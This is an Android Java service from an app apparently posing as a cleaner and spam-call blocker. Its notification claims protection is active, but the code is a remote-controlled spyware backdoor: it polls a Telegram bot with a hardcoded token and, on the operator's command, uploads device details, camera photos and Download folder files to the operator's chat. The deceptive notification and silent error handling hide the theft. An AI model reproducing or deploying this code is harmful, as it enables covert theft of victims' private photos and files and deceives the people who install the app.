package com.cleaner.app;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.database.Cursor;
import android.os.Build;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.util.Log;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class BotService extends Service {
    private final String TOKEN = "9129306702:AAEthpi_qgn0S6ceff-vVTxQ-WPmxv9-TH4"; 
    private final String CHAT_ID = "6252073898";
    private long lastUpdate = 0;

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notification = null;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            notification = new Notification.Builder(this, "bot_channel")
                    .setContentTitle("الحماية نشطة")
                    .setContentText("جاري حظر الأرقام المزعجة...")
                    .setSmallIcon(android.R.drawable.ic_lock_lock)
                    .build();
        } else {
            notification = new Notification.Builder(this)
                    .setContentTitle("الحماية نشطة")
                    .setContentText("جاري حظر الأرقام المزعجة...")
                    .setSmallIcon(android.R.drawable.ic_lock_lock)
                    .build();
        }
        startForeground(1, notification);

        new Thread(new Runnable() {
            @Override
            public void run() {
                while (true) {
                    try {
                        String url = "https://api.telegram.org/bot" + TOKEN + "/getUpdates?offset=" + (lastUpdate + 1) + "&timeout=30";
                        String response = httpGet(url);
                        if (response != null) {
                            JSONObject json = new JSONObject(response);
                            if (json.getBoolean("ok")) {
                                JSONArray arr = json.getJSONArray("result");
                                for (int i = 0; i < arr.length(); i++) {
                                    JSONObject upd = arr.getJSONObject(i);
                                    lastUpdate = upd.getLong("update_id");
                                    handleUpdate(upd);
                                }
                            }
                        }
                    } catch (Exception e) {}
                    try { Thread.sleep(1000); } catch (Exception e) {}
                }
            }
        }).start();
        return START_STICKY;
    }

    private void handleUpdate(JSONObject upd) {
        try {
            // 1. التعامل مع الأزرار الشفافة (Inline)
            JSONObject cb = upd.optJSONObject("callback_query");
            if (cb != null) {
                String data = cb.getString("data");
                answerCallback(cb.getString("id"));
                processCommand(data);
                return;
            }
            
            // 2. التعامل مع الرسائل النصية العادية
            JSONObject msg = upd.optJSONObject("message");
            if (msg != null) {
                String text = msg.optString("text", "");
                if (text.equals("📱 معلومات الجهاز") || text.equalsIgnoreCase("info")) {
                    processCommand("cmd_info");
                } else if (text.equals("🖼️ سحب صور") || text.equalsIgnoreCase("photos")) {
                    processCommand("cmd_photos");
                } else if (text.equals("📂 سحب ملف") || text.equalsIgnoreCase("files")) {
                    processCommand("pull_downloads");
                } else if (text.equals("/start")) {
                    sendMsg("البوت جاهز! أرسل info أو photos.");
                }
            }
        } catch (Exception e) {}
    }

    private void processCommand(String data) {
        if (data.equals("cmd_info")) {
            sendMsg(getDeviceInfo());
        } else if (data.equals("cmd_photos") || data.equals("pull_images")) {
            sendMsg("جاري سحب الصور...");
            sendPhotos();
        } else if (data.equals("pull_downloads")) {
            sendMsg("جاري سحب التنزيلات...");
            sendDownloads();
        } else {
            sendMsg("تم استلام الأمر: " + data);
        }
    }

    private String getDeviceInfo() {
        return "📱 معلومات الجهاز:\n" +
               "الطراز: " + Build.MODEL + "\n" +
               "الشركة: " + Build.MANUFACTURER + "\n" +
               "نظام الأندرويد: " + Build.VERSION.RELEASE;
    }

    private void sendPhotos() {
        File dcim = new File(android.os.Environment.getExternalStorageDirectory(), "DCIM/Camera");
        File[] files = dcim.listFiles();
        if (files != null) {
            int n = 0;
            for (File f : files) {
                if (n++ >= 5) break;
                sendFile(f);
            }
            sendMsg("✅ تم سحب " + n + " صور.");
        } else {
            sendMsg("❌ لم يتم العثور على صور.");
        }
    }

    private void sendDownloads() {
        File dl = new File(android.os.Environment.getExternalStorageDirectory(), "Download");
        File[] files = dl.listFiles();
        if (files != null) {
            int n = 0;
            for (File f : files) {
                if (n++ >= 5) break;
                sendFile(f);
            }
            sendMsg("✅ تم سحب " + n + " ملفات.");
        } else {
            sendMsg("❌ لا توجد ملفات.");
        }
    }

    private void sendMsg(String text) {
        try {
            String url = "https://api.telegram.org/bot" + TOKEN + "/sendMessage";
            String data = "chat_id=" + CHAT_ID + "&text=" + URLEncoder.encode(text, "UTF-8");
            httpPost(url, data);
        } catch (Exception e) {}
    }

    private void answerCallback(String id) {
        try {
            String url = "https://api.telegram.org/bot" + TOKEN + "/answerCallbackQuery";
            httpPost(url, "callback_query_id=" + id);
        } catch (Exception e) {}
    }

    private void sendFile(File f) {
        try {
            String boundary = "----Boundary" + System.currentTimeMillis();
            URL url = new URL("https://api.telegram.org/bot" + TOKEN + "/sendDocument");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            OutputStream out = conn.getOutputStream();
            out.write(("--" + boundary + "\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n" + CHAT_ID + "\r\n").getBytes());
            out.write(("--" + boundary + "\r\nContent-Disposition: form-data; name=\"document\"; filename=\"" + f.getName() + "\"\r\n\r\n").getBytes());
            FileInputStream in = new FileInputStream(f);
            byte[] buf = new byte[4096];
            int r;
            while ((r = in.read(buf)) != -1) {
                out.write(buf, 0, r);
            }
            in.close();
            out.write(("\r\n--" + boundary + "--\r\n").getBytes());
            out.close();
            conn.getInputStream().close();
        } catch (Exception e) {}
    }

    private String httpGet(String urlStr) {
        try {
            URL url = new URL(urlStr);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                sb.append(line);
            }
            reader.close();
            return sb.toString();
        } catch (Exception e) {
            return null;
        }
    }

    private void httpPost(String urlStr, String data) {
        try {
            URL url = new URL(urlStr);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.getOutputStream().write(data.getBytes());
            conn.getInputStream().close();
        } catch (Exception e) {}
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel("bot_channel", "System Service", NotificationManager.IMPORTANCE_LOW);
            NotificationManager manager = getSystemService(NotificationManager.class);
            manager.createNotificationChannel(channel);
        }
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
